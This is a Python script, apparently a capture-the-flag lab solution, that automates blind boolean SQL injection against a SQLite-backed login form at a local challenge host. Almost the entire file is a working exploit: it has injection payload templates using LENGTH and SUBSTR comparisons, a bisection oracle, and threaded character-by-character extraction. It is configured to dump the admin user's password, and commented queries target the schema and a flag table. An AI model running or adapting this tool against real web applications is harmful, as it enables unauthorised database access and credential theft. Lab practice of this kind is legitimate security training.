#!/run/dojo/bin/python3

import requests
import re
import string
from dataclasses import dataclass, field
import logging
from collections.abc import Callable
from functools import partial
from concurrent.futures import ThreadPoolExecutor
from collections import ChainMap  

from py_misclib.l_re import regex_grep_data

# 设置全局记录器等级与格式，WARNING 高于常见标准库日志等级
logging.basicConfig(
    level=logging.WARNING,
    format="%(message)s"
)  

# 设置局部记录器等级，覆盖全局记录器等级
log = logging.getLogger(__name__)
log.setLevel(level=logging.INFO)

class template_obj:
    """
    保存使用过的模板
    - 当前使用二分法，需为数值型比较，且基于 测试值 <= 目标值
    - 另一种方式为位运算，递增位移 >> n 再取最低位 & 1，或更为简单
    """
    sqlite_len_temp: str = """' OR LENGTH(({query}))>={test_num} --"""
    sqlite_char_temp: str = """' OR unicode(SUBSTR(({query}),{start_position},1))>={test_num} --"""

@dataclass(slots=True)
class sqli_obj:
    """
    sqli 配置对象
    """
    len_temp: str
    char_temp: str
    tcp_reuse_flag: bool = True
    tcp_reuse_session: requests.Session|None = field(init=False)
    query: str|None = None
    re_pattern: re.Pattern|None = None
    max_len: int = 128 # 最大数据字符串长度
    hit_str: str|None = None # hit 响应体字符串
    hit_status_code: int|None = None # hit 响应状态码，若存在则优先使用
    charset: str = string.printable # 默认使用可打印字符集，若已知字符集范围可使用精简字符集
    
    # 字符集边界：不进行 init，使用 __post_init__ 构建
    char_min: int = field(init=False)
    char_max: int = field(init=False)

    def __post_init__(self) -> None:
        """
        初始化后
        - 设置字符集边界
        """
        if self.hit_str is None and self.hit_status_code is None:
            raise ValueError("至少设置一个 hit 触点")

        if self.hit_str is not None and self.re_pattern is None:
            raise ValueError("字符串触点需设置匹配模式")

        if self.tcp_reuse_flag:
            self.tcp_reuse_session = requests.Session()

        self.char_min = ord(min(self.charset))
        self.char_max = ord(max(self.charset))

    def is_hit(self, res: requests.Response) -> bool:
        """
        根据触点类型检查对应位置，返回状态码优先于响应体字符串
        """

        result = False
        # 响应状态码型触点
        if self.hit_status_code is not None:
            if self.hit_status_code == res.status_code:
                result = True
        # 响应体字符串型触点
        else:
            grep_data = regex_grep_data(res.text, self.re_pattern)
            if self.hit_str in grep_data:
                result = True

        return result

def sqli_send_req(sqli_conf: sqli_obj, payload: str) -> requests.Response:
    """ 
    每次设置 SQL 注入模板，在任意位置传递暴破载荷。手动配置函数，而非传递参数
    - requests.prepare 对 URL 进行规范化，或需在 prepare 后修改，或使用其他库
    """

    req = requests.Request(
        method = 'POST', 
        # url = "http://127.0.0.1:8000/api/v1/login/",
        # json = {"username":payload, "password":"peter"},
        url = "http://challenge.localhost:80/",
        data={"username":payload, "password":"peter"},
        headers = {
            "Host": "challenge.localhost:80"
        },
    )
    pre_req = req.prepare()

    # 复用 tcp 连接
    if sqli_conf.tcp_reuse_flag:
        session = sqli_conf.tcp_reuse_session
        # requests 自动保存 cookie 到其 prepare（.get .post），但 send 发送的自定义 prepare 不包含

    # 每个尝试均建立新连接
    else:
        session = requests.Session() 

    res = session.send(pre_req)
    return res

def oracle(sqli_conf: sqli_obj, cur_temp: str, temp_dict: dict, guess_num: int) -> bool:
    """
    构建载荷，传递到请求发送函数与检查命中函数
    - 比较符号 <= 
        - 序列为 True, ..., True, False, ..., False
    - 应用
        - 字符串长度
        - 字符 ascii 码

    之后使用 functools.partial() 创建是否命中的预言机闭包
    """

    payload = cur_temp.format_map(ChainMap(temp_dict, {"test_num":guess_num}))
    res = sqli_send_req(sqli_conf, payload)
    return sqli_conf.is_hit(res)

def bisection(cur_oracle: Callable[[int], bool], min_num: int, max_num: int) -> int:
    """
    二分法测试数字
    - 预言机使用 <= 条件运算符，在递减序列 true -> false，寻找右方末尾的 true
    - 范围 [min_num, max_num] 
    """

    # 初始化边界，上界+1 确保覆盖
    low, high = min_num, max_num + 1 
    # 边界差值仍有空间则继续移动边界
    while high - low > 1:
        
        # 取中间点
        # (high - low) // 2 + low
        # (high + low) // 2
        mid = (high + low) >> 1
        log.debug("low %d, mid %d, high %d", low, mid, high)

        # 移动边界
        # 若 >= mid，则移动 low
        if cur_oracle(mid):
            low = mid

        # 否则 < mid，则移动 max
        else:
            high = mid

    # low <= x < high
    # low 即为最终值
    return low

def sqli_get_length(sqli_conf: sqli_obj):
    """
    测试字符串长度
    1. 使用 partial 的部分设置参数函数，构建闭包预言机
    2. 传递到使用二分法函数

    - bisect 库使用 false -> true 的升序排列，若使用需反转 + 1
        ```
        length = bisect.bisect_right(a=range(0, max_len+1), x=False, key=lambda mid: not cur_oracle(mid)) - 1
        ```
    """
    query = sqli_conf.query
    max_len = sqli_conf.max_len
    cur_temp = sqli_conf.len_temp

    # 载荷仅修改长度数字，条件固定为 >=
    # payload = f"""' OR LENGTH(({query}))>={test_len} --"""
    temp_dict = {"query": query}
    cur_oracle = partial(oracle, sqli_conf, cur_temp, temp_dict)
    length = bisection(cur_oracle, 0, max_len)
    
    return length

def sqli_get_data(sqli_conf: sqli_obj, data_length: int, worker_num: int = 6):
    """
    测试字符：
    1. 使用线程池分派每个位置的字符暴破任务
        1. 使用 partial 的部分设置参数函数，构建闭包预言机
        2. 传递到使用二分法函数
    
    2. 收集任务结果
    """
    query = sqli_conf.query
    cur_temp = sqli_conf.char_temp
    min_num = sqli_conf.char_min
    max_num = sqli_conf.char_max

    # 暴破字符，偏移从1而不是0开始
    char_list = []

    def worker(start_position):
        """
        每个任务仅起始位置不同
        """
        temp_dict = {
            "query": query, 
            "start_position": start_position
        }
        
        cur_oracle = partial(oracle, sqli_conf, cur_temp, temp_dict)
        char_ascii = bisection(cur_oracle, min_num, max_num)
        return chr(char_ascii)

    # 创建拥有 max_workers 个线程的线程池
    with ThreadPoolExecutor(max_workers=worker_num) as executor:
        # 旧版 `.map` 无 `buffersize` 来设置任务组大小
        # 相当于拥有 Queue 的任务派发者
        for char in executor.map(worker, range(1, data_length + 1)):
            # 取工作者的结果值
            char_list.append(char)

    return "".join(char_list)

# 查询长度 -> 查询数据
def do_query(sqli_conf: sqli_obj, test_str_len = None):
    """
    半自动暴破数据（否则应当使用 sqlmap）
    - 设置当前数据库对应的长度与字符载荷模板，调用对应函数
        - 传入普通查询，之后被嵌入函数中
        - SQL 函数需被括号包裹

    - 由于每个数据库以及版本的函数不一，每次均需调整
        - 数据库模板保留复用
    """
    log.info("cur_query: %r", sqli_conf.query)
    
    data_length = sqli_get_length(sqli_conf)
    log.info("data_length: %r", data_length)
    
    # 字符暴破调试，查看前几个字符
    if test_str_len is not None: 
        data_length = test_str_len
    data_string = sqli_get_data(sqli_conf, data_length)
    log.info("data_string: %r\n", data_string)





# 使用响应的字符串作为 hit 时，使用正则表达式提取
# re_pattern = re.compile(r'''{"status":"(.+?)"}''')

# do_query("sqlite_version()", full_charset)

# do_query("SELECT GROUP_CONCAT(name, '$') FROM sqlite_master WHERE type = 'table'", sql_charset)

# do_query("SELECT GROUP_CONCAT(name, '$') FROM pragma_table_info('flag')", sql_charset)

# do_query("SELECT flag FROM flag", full_charset)

sqli_conf = sqli_obj(
    re_pattern = re.compile(r'''<body>(.*?),''', re.DOTALL),
    query = "SELECT password FROM users WHERE username='admin'",
    char_temp=template_obj.sqlite_char_temp,
    len_temp=template_obj.sqlite_len_temp,
    hit_str = 'Hello',
    hit_status_code=200
)
do_query(sqli_conf, test_str_len=3)

